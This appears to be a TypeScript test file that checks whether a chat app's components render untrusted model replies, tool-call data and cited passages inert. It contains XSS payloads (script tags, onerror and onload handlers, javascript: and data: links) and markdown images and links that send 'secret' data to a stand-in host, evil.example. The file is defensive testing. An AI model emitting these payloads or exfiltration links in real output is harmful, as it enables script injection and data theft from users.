import { createElement as h } from "react";
import { renderToStaticMarkup } from "react-dom/server";
import { parseHTML } from "linkedom";
import { describe, expect, it } from "vitest";
import { MessageItem } from "@/components/chat/message-item";
import { ToolCallCard } from "@/components/chat/tool-call-card";
import { PersonaContextPanel } from "@/components/persona-context-panel";
import { mockData } from "@/lib/mock-data";
import type { CitationDTO, Message, ToolCall } from "@/lib/types";

/**
 * 009 T087 / threat-model I6 (FR-019b): model output, tool results, passages and memory
 * proposals render as text. A hostile payload produces no script element, no event
 * handler attribute and no javascript:/data: link.
 */
const PAYLOADS = [
  `<script>alert("x")</script>`,
  `<img src=x onerror="alert(1)">`,
  `<a href="javascript:alert(1)">click</a>`,
  `<a href="data:text/html,<script>alert(1)</script>">data</a>`,
  `[link](javascript:alert(1))`,
  `<svg onload="alert(1)"></svg>`,
].join(" ");

/**
 * Fails if the markup contains anything a browser would execute or follow unsafely.
 * Parses the HTML, so escaped text inside attribute values (aria-label etc.) is
 * correctly treated as text.
 */
function expectInert(html: string) {
  const { document } = parseHTML(
    `<!doctype html><html><body>${html}</body></html>`,
  );
  const all = Array.from(document.querySelectorAll("*")) as Element[];
  for (const el of all) {
    const tag = el.tagName.toLowerCase();
    expect(["script", "iframe", "object", "embed"], `<${tag}>`).not.toContain(
      tag,
    );
    for (const attr of Array.from(el.attributes) as Attr[]) {
      expect(attr.name, `<${tag} ${attr.name}>`).not.toMatch(/^on/i);
      if (
        ["href", "src", "action", "formaction", "xlink:href"].includes(
          attr.name,
        )
      )
        expect(attr.value.trim(), `<${tag} ${attr.name}>`).not.toMatch(
          /^(javascript|data|vbscript):/i,
        );
    }
    if (tag === "img")
      expect(el.getAttribute("src"), "<img> from content").not.toBe("x");
  }
}

const personaData = Object.values(mockData.personas)[0];
const persona = personaData.persona;

const citation: CitationDTO = {
  citationId: "c1",
  n: "1",
  kind: "passage",
  sourceId: "s1",
  sourceTitle: `Notes ${PAYLOADS}`,
  sourceKind: "markdown",
  location: `Intro ${PAYLOADS}`,
  passage: `Passage ${PAYLOADS}`,
  contextBefore: PAYLOADS,
  contextAfter: PAYLOADS,
  sourceVersion: 1,
  status: "current",
  conversationId: "conv",
  messageId: "m1",
  liveChunkAvailable: false,
};

/** A persona reply with one known citation, rendered to static HTML. */
function reply(text: string) {
  const message: Message = {
    id: "m2",
    role: "assistant",
    metadata: {
      grounded: true,
      invalidMarkers: [],
      model: "mock:mock",
      status: "complete",
      createdAt: new Date().toISOString(),
    },
    parts: [
      { type: "text", text },
      { type: "data-citation", data: { ...citation, sourceTitle: "Notes" } },
    ],
  };
  return renderToStaticMarkup(
    h(MessageItem, {
      message,
      persona,
      streaming: false,
      toolCalls: [],
      onDecide: () => {},
      onCitation: () => {},
      onContext: () => {},
    }),
  );
}

describe("safe rendering of untrusted content (I6)", () => {
  it("a reply with hostile text, a citation and a memory proposal renders inert", () => {
    const message: Message = {
      id: "m1",
      role: "assistant",
      metadata: {
        grounded: true,
        invalidMarkers: [],
        model: "mock:mock",
        status: "complete",
        createdAt: new Date().toISOString(),
      },
      parts: [
        { type: "text", text: `Here you go ${PAYLOADS} [1]` },
        { type: "data-citation", data: citation },
        {
          type: "data-memory-proposal",
          data: {
            memoryId: "mem1",
            text: `Prefers ${PAYLOADS}`,
            status: "proposed",
            originKind: "passage",
            originLabel: `Doc ${PAYLOADS}`,
            originExcerpt: `Remember ${PAYLOADS}`,
          },
        },
      ],
    };
    const html = renderToStaticMarkup(
      h(MessageItem, {
        message,
        persona,
        streaming: false,
        toolCalls: [],
        onDecide: () => {},
        onCitation: () => {},
        onContext: () => {},
      }),
    );
    expect(html).toContain("Here you go");
    // Raw HTML in a reply is sanitized (R12): the script is gone, not run.
    expect(html).not.toMatch(/<script/i);
    expectInert(html);
  });

  it("a reply's raw HTML keeps only the formatting subset (I6)", () => {
    const html = reply(
      `<b>bold</b> <kbd>Ctrl</kbd> <details><summary>More</summary>Hidden</details>` +
        `<iframe src="https://evil.example"></iframe>` +
        `<span style="color:red" onclick="x()">styled</span>` +
        `<form action="https://evil.example"><input name="q"></form>`,
    );
    const doc = parseHTML(
      `<!doctype html><html><body>${html}</body></html>`,
    ).document;
    expect(doc.querySelector("b")?.textContent).toBe("bold");
    expect(doc.querySelector("kbd")?.textContent).toBe("Ctrl");
    expect(doc.querySelector("details summary")?.textContent).toBe("More");
    for (const tag of ["iframe", "form", "style"])
      expect(doc.querySelector(tag), tag).toBeNull();
    // No inline styles from the reply (the app's own markup may use them).
    expect(doc.querySelector(".reply-markdown")?.innerHTML).not.toMatch(
      /style=/,
    );
    expectInert(html);
  });

  it("a reply's images never load until the owner asks (I7)", () => {
    const html = reply(
      `See ![chart](https://evil.example/pixel.png?d=secret-data) and ` +
        `![local](/api/x) and ![tracker](http://evil.example/t.gif)`,
    );
    const doc = parseHTML(
      `<!doctype html><html><body>${html}</body></html>`,
    ).document;
    // No image element at all: nothing is fetched while the reply is shown.
    expect(doc.querySelectorAll("img").length).toBe(0);
    const button = doc.querySelector("button.reply-image");
    expect(button?.textContent).toContain("evil.example");
    expect(button?.textContent).toContain("chart");
    // Only https images can be shown at all; the others stay as their alt text.
    expect(doc.querySelectorAll("button.reply-image").length).toBe(1);
    expect(html).toContain("tracker");
  });

  it("a reply's links show where they go and open safely (I8)", () => {
    const html = reply(
      `[the docs](https://evil.example/collect?d=secret) and ` +
        `<a href="https://ok.example/page">ok</a> and [bad](javascript:alert(1))`,
    );
    const doc = parseHTML(
      `<!doctype html><html><body>${html}</body></html>`,
    ).document;
    const links = Array.from(doc.querySelectorAll("a")) as Element[];
    expect(links.map((a) => a.getAttribute("href"))).toEqual([
      "https://evil.example/collect?d=secret",
      "https://ok.example/page",
    ]);
    for (const a of links) {
      expect(a.getAttribute("target")).toBe("_blank");
      expect(a.getAttribute("rel")).toBe("noopener noreferrer nofollow");
    }
    // The host is visible next to text that doesn't show it.
    expect(links[0].textContent).toContain("evil.example");
    expectInert(html);
  });

  it("a reply renders Markdown, with citation chips outside code (I6)", () => {
    const html = reply(
      "## Sync\n\nNotes sync **every 5 minutes** [1].\n\n- one\n- two\n\nNot a chip: `[1]`",
    );
    const doc = parseHTML(
      `<!doctype html><html><body>${html}</body></html>`,
    ).document;
    expect(doc.querySelector("h2")?.textContent).toBe("Sync");
    expect(doc.querySelector("strong")?.textContent).toBe("every 5 minutes");
    expect(doc.querySelectorAll("li").length).toBe(2);
    expect(doc.querySelectorAll("button.citation-chip").length).toBe(1);
    expect(doc.querySelector("code")?.textContent).toBe("[1]");
  });

  it("a tool card with hostile arguments, result and error renders inert", () => {
    for (const status of ["pending", "completed", "failed"] as const) {
      const call: ToolCall = {
        id: "t1",
        approvalId: "a1",
        personaId: persona.id,
        personaName: `Wren ${PAYLOADS}`,
        toolName: `lookup ${PAYLOADS}`,
        sourceName: `Src ${PAYLOADS}`,
        kind: "read",
        args: { title: PAYLOADS },
        status,
        result: { content: PAYLOADS },
        error: PAYLOADS,
      };
      expectInert(
        renderToStaticMarkup(
          h(ToolCallCard, { call, persona, onDecide: () => {} }),
        ),
      );
    }
  });

  it("the citation panel renders a hostile passage inert", () => {
    const html = renderToStaticMarkup(
      h(PersonaContextPanel, {
        data: personaData,
        citation,
        onClose: () => {},
        onCitation: () => {},
        onBack: () => {},
        onEdit: () => {},
      }),
    );
    expect(html).toContain("Passage");
    expectInert(html);
  });
});
